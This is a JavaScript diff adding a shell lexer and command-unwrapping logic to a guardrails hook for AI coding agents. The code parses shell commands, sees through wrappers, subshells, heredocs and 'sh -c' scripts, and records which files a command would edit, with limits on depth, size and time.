+       : SHELL_LEX_MAX_DEPTH;
+   const items = [];
+   let cmd = newLexCommand();
+   let cur = newLexWord();
+   let pending = null;
+   let pipedFromPrev = false;
+   const heredocs = [];
+
+   function newLexCommand() {
+     return {
+       kind: "cmd",
+       words: [],
+       dyn: new Set(),
+       redirects: [],
+       heredoc: null,
+       stdinFile: null,
+       hereString: null,
+       piped: false,
+       procSubs: [],
+       redirected: false,
+       unterminated: false,
+       term: "",
+     };
+   }
+   function newLexWord() {
+     return { t: "", started: false, dyn: false, quoted: false, digits: true };
+   }
+   function pushWord() {
+     if (!cur.started) return;
+     const word = cur;
+     cur = newLexWord();
+     if (word.dyn) cmd.dyn.add(word.t);
+     if (pending) {
+       const r = pending;
+       pending = null;
+       if (r.op === "<<") heredocs.push({ cmd, delim: word.t, quoted: word.quoted, strip: r.strip });
+       else if (r.op === "<") cmd.stdinFile = word.t;
+       else if (r.op === "<<<") cmd.hereString = word.t;
+       else if (r.op === ">" && !r.ignore) cmd.redirects.push(word.t);
+       else if (r.op === ">" && r.dup && !/^(\d+|-)$/.test(word.t)) cmd.redirects.push(word.t);
+       return;
+     }
+     cmd.words.push(word.t);
+   }
+   function endCommand(pipe, term = "") {
+     pushWord();
+     pending = null;
+     if (cmd.words.length > 0 || cmd.redirects.length > 0 || cmd.stdinFile || cmd.heredoc) {
+       cmd.piped = pipedFromPrev;
+       cmd.term = term;
+       items.push(cmd);
+     }
+     pipedFromPrev = pipe;
+     cmd = newLexCommand();
+   }
+   function subshell(body) {
+     if (depth + 1 > maxDepth) {
+       // Too deep a nesting skips that body only: the commands after it are still judged.
+       if (st && typeof evidenceLimit === "function") evidenceLimit(st, "depth", false);
+       return;
+     }
+     items.push({ kind: "open" });
+     items.push(...lexShell(body, st, depth + 1));
+     items.push({ kind: "close" });
+   }
+   function add(ch) {
+     cur.t += ch;
+     cur.started = true;
+     if (!/\d/.test(ch)) cur.digits = false;
+   }
+   function scanParamExpansion(openBrace, outerDouble) {
+     const stack = [outerDouble ? "{d" : "{"];
+     for (let j = openBrace + 1; j < text.length; j++) {
+       if (st && j % 512 === 0 && typeof evidenceExpired === "function" && evidenceExpired(st)) {
+         return text.length;
+       }
+       const top = stack[stack.length - 1];
+       const c = text[j];
+       if (c === "\\") {
+         if (j + 1 >= text.length) break;
+         j++;
+         continue;
+       }
+       if (top === '"') {
+         if (c === '"') stack.pop();
+         else if (c === "$" && text[j + 1] === "(") {
+           const end = matchParen(text, j + 2);
+           if (text[j + 2] !== "(") subshell(text.slice(j + 2, end));
+           if (end >= text.length) break;
+           j = end;
+         } else if (c === "$" && text[j + 1] === "{") {
+           stack.push("{d");
+           j++;
+         } else if (c === "`") {
+           const end = findBacktickEnd(text, j);
+           subshell(text.slice(j + 1, end < 0 ? text.length : end));
+           if (end < 0) break;
+           j = end;
+         }
+         continue;
+       }
+       if (c === "}") {
+         stack.pop();
+         if (stack.length === 0) return j;
+         continue;
+       }
+       if (c === "'" && top === "{") {
+         const end = text.indexOf("'", j + 1);
+         if (end < 0) break;
+         j = end;
+       } else if (c === "$" && text[j + 1] === "'" && top === "{") {
+         const q = decodeAnsiCQuote(text, j + 1);
+         if (q.unterminated) break;
+         j = q.end;
+       } else if (c === "$" && text[j + 1] === '"' && top === "{") {
+         stack.push('"');
+         j++;
+       } else if (c === '"') {
+         stack.push('"');
+       } else if (c === "$" && text[j + 1] === "(") {
+         const end = matchParen(text, j + 2);
+         if (text[j + 2] !== "(") subshell(text.slice(j + 2, end));
+         if (end >= text.length) break;
+         j = end;
+       } else if (c === "$" && text[j + 1] === "{") {
+         stack.push(top);
+         j++;
+       } else if (c === "`") {
+         const end = findBacktickEnd(text, j);
+         subshell(text.slice(j + 1, end < 0 ? text.length : end));
+         if (end < 0) break;
+         j = end;
+       }
+     }
+     cmd.unterminated = true;
+     return text.length;
+   }
+   function expansion(i, inDouble = false) {
+     // text[i] === "$"; returns the index of the last consumed char.
+     const next = text[i + 1];
+     if (next === "(") {
+       const end = matchParen(text, i + 2);
+       if (end >= text.length) cmd.unterminated = true;
+       if (text[i + 2] !== "(") subshell(text.slice(i + 2, end));
+       cur.dyn = true;
+       cur.t += "\u0000";
+       cur.started = true;
+       cur.digits = false;
+       return end;
+     }
+     if (next === "{") {
+       const end = scanParamExpansion(i + 1, inDouble);
+       cur.dyn = true;
+       cur.t += text.slice(i, end + 1);
+       cur.started = true;
+       cur.digits = false;
+       return end;
+     }
+     if (next === "$") {
+       // `$$` is the process id: consume both so the second `$` cannot open `$'...'`.
+       cur.dyn = true;
+       add("$");
+       add("$");
+       return i + 1;
+     }
+     if (next && /[A-Za-z0-9_@*#?!-]/.test(next)) cur.dyn = true;
+     add("$");
+     return i;
+   }
+   function backtick(i) {
+     const end = findBacktickEnd(text, i);
+     if (end < 0) cmd.unterminated = true;
+     subshell(text.slice(i + 1, end < 0 ? text.length : end));
+     cur.dyn = true;
+     cur.t += "\u0000";
+     cur.started = true;
+     cur.digits = false;
+     return end < 0 ? text.length : end;
+   }
+   function readDoubleQuote(quotePos) {
+     cur.started = true;
+     cur.quoted = true;
+     cur.digits = false;
+     let j = quotePos + 1;
+     for (; j < text.length && text[j] !== '"'; j++) {
+       const c = text[j];
+       if (c === "\\" && j + 1 < text.length) {
+         const n = text[j + 1];
+         if (n === "\n") j++;
+         else if (/["\\$`]/.test(n)) cur.t += text[++j];
+         else cur.t += c;
+       } else if (c === "$") j = expansion(j, true);
+       else if (c === "`") j = backtick(j);
+       else cur.t += c;
+     }
+     if (j >= text.length) cmd.unterminated = true;
+     return j;
+   }
+   function readHeredocBodies(from) {
+     let i = from;
+     for (const h of heredocs.splice(0)) {
+       const lines = [];
+       while (i < text.length) {
+         let eol = text.indexOf("\n", i);
+         if (eol < 0) eol = text.length;
+         const line = text.slice(i, eol);
+         i = Math.min(eol + 1, text.length);
+         if ((h.strip ? line.replace(/^\t+/, "") : line) === h.delim) break;
+         lines.push(line);
+       }
+       h.cmd.heredoc = { body: lines.join("\n"), quoted: h.quoted };
+     }
+     return i;
+   }
+
+   // Inside `(( ))` and `$[ ]`, `<<` is a shift, not a heredoc; the lexer cannot tell the
+   // two apart in every shape, so it reads a shift as plain text and raises a limit.
+   let arithParens = 0;
+   let arithBrackets = 0;
+
+   for (let i = 0; i < text.length; i++) {
+     if (st && i % 512 === 0 && typeof evidenceExpired === "function" && evidenceExpired(st)) break;
+     const ch = text[i];
+     if (ch === "\\") {
+       if (text[i + 1] === "\n") {
+         i++;
+         continue;
+       }
+       if (i + 1 < text.length) add(text[++i]);
+       cur.quoted = true;
+       continue;
+     }
+     if (ch === "'") {
+       const end = text.indexOf("'", i + 1);
+       if (end < 0) cmd.unterminated = true;
+       cur.t += text.slice(i + 1, end < 0 ? text.length : end);
+       cur.started = true;
+       cur.quoted = true;
+       cur.digits = false;
+       i = end < 0 ? text.length : end;
+       continue;
+     }
+     if (ch === '"') {
+       i = readDoubleQuote(i);
+       continue;
+     }
+     if (ch === "`") {
+       i = backtick(i);
+       continue;
+     }
+     if (ch === "$") {
+       if (text[i + 1] === "'") {
+         const q = decodeAnsiCQuote(text, i + 1);
+         cur.t += q.value;
+         cur.started = true;
+         cur.quoted = true;
+         cur.digits = false;
+         if (q.unterminated) cmd.unterminated = true;
+         i = q.end;
+       } else if (text[i + 1] === '"') {
+         i = readDoubleQuote(i + 1);
+       } else {
+         i = expansion(i, false);
+       }
+       continue;
+     }
+     if (ch === "#" && !cur.started) {
+       const eol = text.indexOf("\n", i);
+       i = eol < 0 ? text.length : eol - 1;
+       continue;
+     }
+     if (ch === "\n") {
+       endCommand(false);
+       i = readHeredocBodies(i + 1) - 1;
+       continue;
+     }
+     if (/\s/.test(ch)) {
+       pushWord();
+       continue;
+     }
+     if (ch === ";") {
+       endCommand(false, ";");
+       continue;
+     }
+     if (ch === "&") {
+       if (text[i + 1] === "&") {
+         endCommand(false, "&&");
+         i++;
+       } else if (text[i + 1] === ">") {
+         pushWord();
+         cmd.redirected = true;
+         pending = { op: ">", ignore: false };
+         i += text[i + 2] === ">" ? 2 : 1;
+       } else {
+         endCommand(false, "&");
+       }
+       continue;
+     }
+     if (ch === "|") {
+       const term = text[i + 1] === "|" ? "||" : text[i + 1] === "&" ? "|&" : "|";
+       endCommand(true, term);
+       if (term === "||") {
+         pipedFromPrev = false;
+         i++;
+       } else if (term === "|&") i++;
+       continue;
+     }
+     if (ch === "(" || ch === ")") {
+       if (ch === ")") arithParens = Math.max(0, arithParens - 1);
+       else if (arithParens > 0 || (text[i + 1] === "(" && !cur.started)) arithParens++;
+       endCommand(false);
+       items.push({ kind: ch === "(" ? "open" : "close" });
+       continue;
+     }
+     if ((ch === "<" || ch === ">") && text[i + 1] === "(") {
+       // Process substitution: its body runs, and the word is a path to its output.
+       const end = matchParen(text, i + 2);
+       subshell(text.slice(i + 2, end));
+       cmd.procSubs.push(text.slice(i + 2, end));
+       cur.dyn = true;
+       cur.t += "\u0000";
+       cur.started = true;
+       cur.digits = false;
+       i = end;
+       continue;
+     }
+     if (ch === "<" && text[i + 1] === "<" && (arithParens > 0 || arithBrackets > 0)) {
+       if (st && typeof evidenceLimit === "function") evidenceLimit(st, "arith-heredoc", false);
+       add("<");
+       add("<");
+       i++;
+       continue;
+     }
+     if (ch === ">" || ch === "<") {
+       cmd.redirected = true;
+       let fd = false;
+       let stdoutFd = false;
+       if (cur.started && cur.digits && !cur.quoted) {
+         fd = true;
+         stdoutFd = ch === ">" && cur.t === "1";
+         cur = newLexWord();
+       } else pushWord();
+       let op = ch;
+       let strip = false;
+       let ignore = fd && !stdoutFd;
+       let dup = false;
+       let j = i + 1;
+       if (ch === ">") {
+         if (text[j] === ">" || text[j] === "|") j++;
+         else if (text[j] === "&") {
+           ignore = true;
+           dup = !fd || stdoutFd;
+           j++;
+         }
+       } else if (text[j] === "<") {
+         j++;
+         if (text[j] === "<") {
+           op = "<<<";
+           j++;
+         } else {
+           op = "<<";
+           if (text[j] === "-") {
+             strip = true;
+             j++;
+           }
+         }
+       } else if (text[j] === "&") {
+         op = ">";
+         ignore = true;
+         j++;
+       } else if (text[j] === ">") {
+         j++;
+       }
+       i = j - 1;
+       pending = { op, strip, ignore, dup };
+       continue;
+     }
+     if (!cur.started && ch === "~") cur.dyn = true;
+     if (ch === "*" || ch === "?" || ch === "[") cur.dyn = true;
+     if (ch === "[" && (arithBrackets > 0 || cur.t.endsWith("$"))) arithBrackets++;
+     else if (ch === "]" && arithBrackets > 0) arithBrackets--;
+     add(ch);
+   }
+   endCommand(false);
+   readHeredocBodies(text.length);
+   return items;
+ }
+
+ // --- Shell command unwrapping: shared across all five guardrails hooks.
+ // Needs `path` in scope and `matchParen` / `lexShell` from `shell-lex.js`.
+
+ /** Wrappers that precede the real command; skipped when finding a command's program. */
+ const CMD_WRAPPERS = new Set([
+   "sudo",
+   "env",
+   "time",
+   "nohup",
+   "nice",
+   "command",
+   "exec",
+   "xargs",
+   "timeout",
+   "stdbuf",
+   "builtin",
+   "noglob",
+   "doas",
+   "setsid",
+   "busybox",
+ ]);
+
+ /** Per program (wrappers too): the short letters and long options whose value is the next word. */
+ const VALUE_OPTIONS = {
+   grep: [
+     "ABCDdefm",
+     [
+       "--regexp",
+       "--file",
+       "--after-context",
+       "--before-context",
+       "--context",
+       "--max-count",
+       "--include",
+       "--exclude",
+       "--exclude-dir",
+       "--label",
+     ],
+   ],
+   rg: [
+     "ABCMTefgjmrt",
+     [
+       "--regexp",
+       "--file",
+       "--glob",
+       "--iglob",
+       "--type",
+       "--type-not",
+       "--max-count",
+       "--after-context",
+       "--before-context",
+       "--context",
+       "--replace",
+       "--max-depth",
+       "--threads",
+     ],
+   ],
+   ag: ["ABCGgm", ["--after", "--before", "--context", "--max-count", "--file-search-regex"]],
+   sed: ["efl", ["--expression", "--file", "--line-length"]],
+   awk: ["Ffv", ["--file", "--assign", "--field-separator"]],
+   sort: ["kotST", ["--key", "--output", "--field-separator"]],
+   cut: ["bcdf", ["--bytes", "--characters", "--delimiter", "--fields"]],
+   head: ["cn", ["--bytes", "--lines"]],
+   tail: ["cn", ["--bytes", "--lines"]],
+   scp: ["cFiJloPS", []],
+   rsync: ["e", ["--rsh"]],
+   xargs: ["InPLsdEaJ", ["--max-args", "--max-procs", "--max-chars", "--delimiter", "--arg-file"]],
+   sudo: [
+     "ughpCDRTUrt",
+     [
+       "--user",
+       "--group",
+       "--host",
+       "--prompt",
+       "--chdir",
+       "--chroot",
+       "--close-from",
+       "--other-user",
+       "--role",
+       "--type",
+     ],
+   ],
+   doas: ["uC", []],
+   nice: ["n", ["--adjustment"]],
+   env: ["uCSa", ["--unset", "--chdir", "--split-string", "--argv0"]],
+   timeout: ["ks", ["--kill-after", "--signal"]],
+   exec: ["a", []],
+   stdbuf: ["ioe", ["--input", "--output", "--error"]],
+   pnpm: ["CF", ["--dir", "--filter", "--workspace-concurrency"]],
+   npm: ["C", ["--prefix", "--workspace", "--userconfig"]],
+   bun: ["", ["--cwd", "--config"]],
+ };
+ VALUE_OPTIONS.egrep = VALUE_OPTIONS.fgrep = VALUE_OPTIONS.grep;
+
+ /** Whether option word `w` takes the next word as its value by `spec`, a `VALUE_OPTIONS` row. */
+ function takesValue(spec, w) {
+   if (!spec || w.length < 2 || w.includes("=")) return false;
+   if (w.startsWith("--")) return spec[1].includes(w);
+   // The first value letter of a cluster takes the rest of the word (`-uroot`), so the next
+   // word is its value only when that letter ends the cluster (`-Eu root`).
+   return [...w.slice(1)].findIndex((ch) => spec[0].includes(ch)) === w.length - 2;
+ }
+
+ const SHELLS = new Set(["sh", "bash", "zsh", "dash", "ksh"]);
+
+ /** A word that is safe to pass to a shell unquoted. */
+ const PLAIN_WORD_RE = /^[A-Za-z0-9_\/.,:=+@%-]+$/;
+
+ /**
+  * A host's command field as shell text: a string as is; an argv array with each element
+  * shell-quoted, so `["bash", "-lc", "git push -f"]` reads its script as one word. Else null.
+  */
+ function shellCommandText(command) {
+   if (typeof command === "string") return command;
+   if (!Array.isArray(command) || !command.every((w) => typeof w === "string")) return null;
+   return command
+     .map((w) => (PLAIN_WORD_RE.test(w) ? w : "'" + w.split("'").join("'\\''") + "'"))
+     .join(" ");
+ }
+
+ /**
+  * A shell's script source: `{ script }` for the operand of `-c`, `{ stdin: true }` when it reads
+  * stdin (no operand, `-s`, `-`), or `{ operand }` for a script file. Options are read the way
+  * bash reads them: every option word before the first operand, `-o` / `-O` take a value, and
+  * `--` or `-` ends the options.
+  */
+ function shellScriptSource(words) {
+   let dashC = false;
+   let dashS = false;
+   let i = 1;
+   for (; i < words.length; i++) {
+     const w = words[i];
+     if (w === "--" || w === "-") {
+       i++;
+       break;
+     }
+     if (!/^[-+]/.test(w)) break;
+     if (w.startsWith("--")) {
+       if (w === "--rcfile" || w === "--init-file") i++;
+       continue;
+     }
+     if (w[0] === "-" && w.includes("c")) dashC = true;
+     if (w[0] === "-" && w.includes("s")) dashS = true;
+     if (/[oO]/.test(w)) i++;
+   }
+   if (dashC) return { script: words[i] };
+   if (dashS || i >= words.length) return { stdin: true };
+   return { operand: words[i] };
+ }
+
+ /** The text a command prints when it only prints literal text (`echo`, `printf`, `cat <<`), else null. */
+ function literalOutput(item, words) {
+   const program = (words[0] || "").replace(/^.*\//, "");
+   if (program === "cat" && words.length === 1) {
+     if (item.heredoc) return item.heredoc.body;
+     if (item.hereString !== null) return item.hereString;
+     return null;
+   }
+   const args = words.slice(1).map((w) => w.replace(/\u0000/g, ""));
+   if (program === "echo") {
+     while (/^-[neE]+$/.test(args[0] || "")) args.shift();
+     return args.join(" ");
+   }
+   if (program === "printf" && args.length > 0) {
+     return args.length > 1 ? args.slice(1).join("\n") : args[0].replace(/\\n/g, "\n");
+   }
+   return null;
+ }
+
+ /** `text` cut to at most `limit` bytes of UTF-8, at the last whole character. */
+ function cutUtf8(text, limit) {
+   const buf = Buffer.from(text, "utf8");
+   if (buf.length <= limit) return text;
+   let end = limit;
+   // A continuation byte (10xxxxxx) at the cut belongs to a character that does not fit.
+   while (end > 0 && (buf[end] & 0xc0) === 0x80) end--;
+   return buf.subarray(0, end).toString("utf8");
+ }
+
+ /** Each `$(…)` and backtick body in an unquoted heredoc body, which the shell expands. */
+ function heredocSubstitutions(body) {
+   const out = [];
+   for (let i = 0; i < body.length; i++) {
+     if (body[i] === "\\") i++;
+     else if (body[i] === "$" && body[i + 1] === "(" && body[i + 2] !== "(") {
+       const end = matchParen(body, i + 2);
+       out.push(body.slice(i + 2, end));
+       i = end;
+     } else if (body[i] === "`") {
+       const end = body.indexOf("`", i + 1);
+       out.push(body.slice(i + 1, end < 0 ? body.length : end));
+       i = end < 0 ? body.length : end;
+     }
+   }
+   return out;
+ }
+
+ const EVIDENCE_LIMITS = {
+   commandBytes: 256 * 1024,
+   depth: 3,
+   targets: 64,
+   targetChars: 160,
+   deadlineMs: 200,
+ };
+
+ /**
+  * The call context a hook passes: the effective directory, the workspace root, and `dirs`,
+  * the directories that locate the network allowlist, most authoritative first: the workspace
+  * roots (Cursor `workspace_roots`; Antigravity `workspacePaths`, carried over by its payload
+  * adapter), the payload `cwd` (Claude, Codex, Cursor), then the hook process's own cwd —
+  * which on Antigravity is the plugin dir, not the repo.
+  */
+ function hookContext(payload) {
+   const p = payload && typeof payload === "object" ? payload : {};
+   const roots = Array.isArray(p.workspace_roots) ? p.workspace_roots : [];
+   const root = roots.find((r) => typeof r === "string" && r) || undefined;
+   const cwd = typeof p.cwd === "string" && p.cwd ? p.cwd : undefined;
+   const dirs = [...roots, cwd, process.cwd()].filter((d) => typeof d === "string" && d !== "");
+   return { cwd, root, dirs };
+ }
+
+ /** This process's own CPU time in ms; scheduler contention does not inflate it. */
+ function cpuMs() {
+   const u = process.cpuUsage();
+   return (u.user + u.system) / 1000;
+ }
+
+ function newEvidence(ctx) {
+   const cwd = path.resolve((ctx && ctx.cwd) || process.cwd());
+   const root = path.resolve((ctx && ctx.root) || (ctx && ctx.cwd) || process.cwd());
+   return {
+     root,
+     baseCwd: cwd,
+     targets: [],
+     seen: new Set(),
+     uncertain: new Set(),
+     limit: null,
+     halted: false,
+     startWall: Date.now(),
+     startCpu: cpuMs(),
+   };
+ }
+
+ /** Record the first limit; `halt` stops all further analysis (a prefix is kept). */
+ function evidenceLimit(st, reason, halt = true) {
+   if (!st.limit) st.limit = reason;
+   if (halt) st.halted = true;
+ }
+
+ function evidenceExpired(st) {
+   if (st.halted) return true;
+   // The deadline counts the process's own CPU time, so machine load cannot trip it;
+   // a wall-clock backstop (4x) still bounds a stalled process.
+   if (
+     cpuMs() - st.startCpu > EVIDENCE_LIMITS.deadlineMs ||
+     Date.now() - st.startWall > EVIDENCE_LIMITS.deadlineMs * 4
+   ) {
+     evidenceLimit(st, "deadline");
+     return true;
+   }
+   return false;
+ }
+
+ const KEYWORD_PREFIX = new Set([
+   "then",
+   "do",
+   "else",
+   "elif",
+   "if",
+   "while",
+   "until",
+   "!",
+   "{",
+   "}",
+   "time",
+ ]);
+
+ /**
+  * Strip assignments, wrappers (with their options, the arguments those options take and
+  * the `timeout` duration), reserved words and a `function NAME` head ahead of the real program.
+  * `prefix` is the stripped words.
+  */
+ function stripCommandPrefix(words) {
+   let i = 0;
+   while (i < words.length) {
+     const word = words[i];
+     const isAssign = /^[A-Za-z_][A-Za-z0-9_]*=/.test(word);
+     const wrapper = isAssign ? "" : word.replace(/^.*\//, "");
+     if (
+       !isAssign &&
+       !CMD_WRAPPERS.has(wrapper) &&
+       !KEYWORD_PREFIX.has(word) &&
+       word !== "function"
+     ) {
+       break;
+     }
+     // `function NAME` heads a definition; its body is the command.
+     i += word === "function" ? 2 : 1;
+     if (!CMD_WRAPPERS.has(wrapper)) continue;
+     while (
+       i < words.length &&
+       ((words[i].startsWith("-") && words[i].length > 1) || (wrapper === "env" && words[i] === "-"))
+     ) {
+       const opt = words[i++];
+       if (opt === "--") break;
+       if (takesValue(VALUE_OPTIONS[wrapper], opt)) i++;
+     }
+     if (wrapper === "timeout" && i < words.length) i++;
+   }
+   return { words: words.slice(i), prefix: words.slice(0, i) };
+ }
+
+ /** Extract the inline or next-word script of an `env` `-S` / `--split-string` option. */
+ function envSplitValue(opt, next) {
+   if (opt === "--split-string") return next || "";
+   if (opt.startsWith("--split-string=")) return opt.slice("--split-string=".length);
+   if (opt.startsWith("--") || opt === "-") return null;
+   const idx = [...opt.slice(1)].findIndex((ch) => VALUE_OPTIONS.env[0].includes(ch));
+   if (idx < 0 || opt[idx + 1] !== "S") return null;
+   return opt.slice(idx + 2) || next || "";
+ }
+
+ /** The command text `env -S` / `env --split-string` runs from `prefix` and `words`, else null. */
+ function envSplitScript(prefix, words) {
+   let i = 0;
+   while (i < prefix.length) {
+     const word = prefix[i];
+     const isAssign = /^[A-Za-z_][A-Za-z0-9_]*=/.test(word);
+     const wrapper = isAssign ? "" : word.replace(/^.*\//, "");
+     i += word === "function" ? 2 : 1;
+     if (!CMD_WRAPPERS.has(wrapper)) continue;
+     while (
+       i < prefix.length &&
+       ((prefix[i].startsWith("-") && prefix[i].length > 1) ||
+         (wrapper === "env" && prefix[i] === "-"))
+     ) {
+       const opt = prefix[i++];
+       if (opt === "--") break;
+       if (wrapper === "env") {
+         const script = envSplitValue(opt, prefix[i]);
+         if (script !== null) return [script, ...words].filter(Boolean).join(" ");
+       }
+       if (takesValue(VALUE_OPTIONS[wrapper], opt)) i++;
+     }
+     if (wrapper === "timeout" && i < prefix.length) i++;
+   }
+   return null;
+ }
+
+ /**
+  * Positional operands of `args` (a command's words after its program): non-option words and
+  * everything after `--`, skipping the value of each option `spec` (`VALUE_OPTIONS`) names.
+  */
+ function operands(args, spec) {
+   const out = [];
+   for (let i = 0; i < args.length; i++) {
+     if (args[i] === "--") return out.concat(args.slice(i + 1));
+     if (args[i] === "-" || !args[i].startsWith("-")) out.push(args[i]);
+     else if (takesValue(spec, args[i])) i++;
+   }
+   return out;
+ }
+
+ /**
+  * The simple commands a shell text runs, quote-aware (`lexShell`): each list and pipeline
+  * member, the bodies of `$(…)`, backticks, subshells and `<(…)`, the script of a `sh -c '…'`,
+  * the words of `eval`, the string of `env -S`, the command of `find -exec`, a heredoc or
+  * here-string fed to a shell, the literal text `echo`, `printf` or `cat <<` pipes into a shell
+  * or a `<(…)` hands to a shell or `source`, and the substitutions of an unquoted heredoc,
+  * to depth 3. Each is `{ program, words, prefix, redirects, stdinFile, dyn, scope }`.
+  */
+ function shellCommands(text, st = newEvidence()) {
+   const out = [];
+   let nextScope = 0;
+   const collect = (src, depth, outer) => {
+     const scope = [...outer, nextScope++];
+     let prev = null;
+     for (const item of lexShell(src, st, depth)) {
+       if (item.kind === "open") scope.push(nextScope++);
+       else if (item.kind === "close" && scope.length > outer.length + 1) scope.pop();
+       if (item.kind !== "cmd") continue;
+       const before = prev;
+       prev = item;
+       judge(item, item.words, depth, scope, before);
+     }
+   };
+   const judge = (item, rawWords, depth, scope, before) => {
+     const { words, prefix } = stripCommandPrefix(rawWords);
+     const program = (words[0] || "").replace(/^.*\//, "");
+     out.push({
+       program,
+       words,
+       prefix,
+       redirects: item.redirects,
+       stdinFile: item.stdinFile,
+       dyn: [...item.dyn],
+       scope: [...scope],
+     });
+     if (item.heredoc && !item.heredoc.quoted && depth < EVIDENCE_LIMITS.depth) {
+       for (const body of heredocSubstitutions(item.heredoc.body)) collect(body, depth + 1, scope);
+     }
+     const scripts = [];
+     const envScript = envSplitScript(prefix, words);
+     if (envScript) scripts.push(envScript.replace(/\u0000/g, ""));
+     if (program === "eval") {
+       const evalArgs = words[1] === "--" ? words.slice(2) : words.slice(1);
+       scripts.push(evalArgs.join(" ").replace(/\u0000/g, ""));
+     }
+     if (program === "find") {
+       for (let i = 1; i < words.length; i++) {
+         if (!/^-(exec|execdir|ok|okdir)$/.test(words[i])) continue;
+         let end = i + 1;
+         while (end < words.length && words[end] !== ";" && words[end] !== "+") end++;
+         const run = { ...item, redirects: [], stdinFile: null, heredoc: null, hereString: null };
+         Object.assign(run, { piped: false, procSubs: [], dyn: new Set([...item.dyn, "{}"]) });
+         judge(run, words.slice(i + 1, end), depth, scope, null);
+         i = end;
+       }
+     }
+     if (SHELLS.has(program) || program === "source" || program === ".") {
+       const src = SHELLS.has(program) ? shellScriptSource(words) : { operand: words[1] };
+       if (src.script !== undefined) scripts.push(src.script.replace(/\u0000/g, ""));
+       else if (src.operand === "\u0000" && item.procSubs.length > 0) {
+         for (const body of item.procSubs) {
+           const inner = lexShell(body, st, depth + 1).filter((c) => c.kind === "cmd");
+           const last = inner[inner.length - 1];
+           const text = last && literalOutput(last, stripCommandPrefix(last.words).words);
+           if (text) scripts.push(text);
+         }
+       } else if (src.stdin) {
+         if (item.heredoc) scripts.push(item.heredoc.body);
+         else if (item.hereString !== null) scripts.push(item.hereString);
+         else if (item.piped && before) {
+           const text = literalOutput(before, stripCommandPrefix(before.words).words);
+           if (text) scripts.push(text);
+         }
+       }
+     }
+     if (!scripts.some(Boolean)) return;
+     if (depth >= EVIDENCE_LIMITS.depth) {
+       evidenceLimit(st, "depth", false);
+       return;
+     }
+     for (const script of scripts.filter(Boolean)) collect(script, depth + 1, scope);
+   };
+   const cut = cutUtf8(String(text), EVIDENCE_LIMITS.commandBytes);
+   if (cut.length < String(text).length) evidenceLimit(st, "command-size", false);
+   collect(cut, 0, []);
+   return out;
+ }
+
+ // --- Shell edit detection: spliced into the Claude, Cursor, Codex and Antigravity guardrails
+ // hooks. Needs `fs` and `path` in scope, `guardrails-cmd.js` above it, and `parseGit` from
+ // `guardrails-deny.js` spliced beside it.
+
+ // --- Shell edit evidence -----------------------------------------------------
+ //
+ // Lexical evidence for "this command edits files", read only from the commands that match
+ // `KNOWN_WRITERS` or redirect output: ordered unique exact targets, an independent
+ // uncertainty set and at most one analysis limit. Nothing is executed and no file is read.
+
+ /** Source-ish extensions: a write into one of these is plausibly a file edit. */
+ const SOURCE_EXT_RE =
+   /\.(ts|tsx|js|jsx|cjs|mjs|json|jsonl|md|sh|bash|py|rb|go|rs|java|css|scss|html|ya?ml|toml|sql)$/i;
+
+ /** Agent-read locations an edit reaches even without a source extension. */
+ const EVIDENCE_AGENT_READ_RE =
+   /(?:^|\/)(?:\.agents|\.bkit)\/|(?:^|\/)(?:AGENTS|CLAUDE|GEMINI)\.md$/;
+
+ function isQuietLiteral(literal) {
+   return (
+     /^\/(dev|tmp|private\/tmp|var\/folders|var\/tmp)\//.test(literal) ||
+     /\.(log|bak|tmp|out|err|orig)$/i.test(literal)
+   );
+ }
+
+ function insideRoot(st, abs) {
+   const rel = path.relative(st.root, abs);
+   return rel !== ".." && !rel.startsWith(".." + path.sep) && !path.isAbsolute(rel);
+ }
+
+ /**
+  * Add one literal target. `force` skips the source-extension filter (in-place editors and
+  * formatters name files whatever their extension); a forced target that is a directory is
+  * uncertainty. A relative target under an unresolved directory is uncertainty, never a
+  * guessed path.
+  */
+ function addEvidenceTarget(st, literal, cwd, force) {
+   if (evidenceExpired(st) || !literal) return;
+   if (!force && !SOURCE_EXT_RE.test(literal) && !EVIDENCE_AGENT_READ_RE.test(literal)) return;
+   if (/\.(log|bak|tmp|out|err|orig)$/i.test(literal)) return;
+   if (cwd === null && !path.isAbsolute(literal)) {
+     st.uncertain.add("unresolved-directory");
+     return;
+   }
+   const abs = path.resolve(cwd === null ? path.sep : cwd, literal);
+   if (isQuietLiteral(literal) && !insideRoot(st, abs)) return;
+   const shown = insideRoot(st, abs) ? path.relative(st.root, abs).split(path.sep).join("/") : abs;
+   // A target reaches hook output: control characters, backticks, overlong names and
+   // directories become uncertainty instead of text.
+   if (
+     shown === "" ||
+     shown.length > EVIDENCE_LIMITS.targetChars ||
+     (force && fs.statSync(abs, { throwIfNoEntry: false })?.isDirectory()) ||
+     /[\u0000-\u001f\u007f-\u009f\u2028\u2029`]/.test(shown)
+   ) {
+     st.uncertain.add("unresolved-target");
+     return;
+   }
+   if (st.seen.has(shown)) return;
+   if (st.targets.length >= EVIDENCE_LIMITS.targets) {
+     evidenceLimit(st, "target-count");
+     return;
+   }
+   st.seen.add(shown);
+   st.targets.push(shown);
+ }
+
+ /** A target word: dynamic ones are uncertain when they could name a source file. */
+ function addWordTarget(st, cmd, text, cwd, force) {
+   if (cmd.dyn.includes(text)) {
+     if (force || SOURCE_EXT_RE.test(text.replace(/\u0000/g, ""))) {
+       if (!/^\$[A-Za-z_{][A-Za-z0-9_}]*$/.test(text) || force)
+         st.uncertain.add("unresolved-target");
+     }
+     return;
+   }
+   addEvidenceTarget(st, text, cwd, force);
+ }
+
+ function resolveCwd(cwd, dir) {
+   if (cwd === null) return path.isAbsolute(dir) ? path.resolve(dir) : null;
+   return path.resolve(cwd, dir);
+ }
+
+ // --- Known writers -------------------------------------------------------------
+
+ /**
+  * In-place operands of an editor call, or null when it does not edit in place. `flag(a)` reads
+  * one option word: `"in-place"`, `"script"` (the program is an option value, so the first
+  * operand is a file), `"script+1"` / `"value"` (the next word is that value) or null. Without
+  * a script option the first operand is the program.
+  */
+ function inPlaceOperands(args, flag) {
+   let inPlace = false;
+   let script = false;
+   const pos = [];
+   for (let i = 0; i < args.length; i++) {
+     const a = args[i];
+     if (a === "--") {
+       pos.push(...args.slice(i + 1));
+       break;
+     }
+     if (!a.startsWith("-") || a === "-") {
+       pos.push(a);
+       continue;
+     }
+     const kind = flag(a, args[i + 1]);
+     if (kind === "in-place") inPlace = true;
+     else if (kind === "in-place+1") {
+       inPlace = true;
+       i++;
+     } else if (kind === "script") script = true;
+     else if (kind === "script+1") {
+       script = true;
+       i++;
+     } else if (kind === "value") i++;
+   }
+   if (!inPlace) return null;
+   if (!script) pos.shift();
+   return pos;
+ }
+
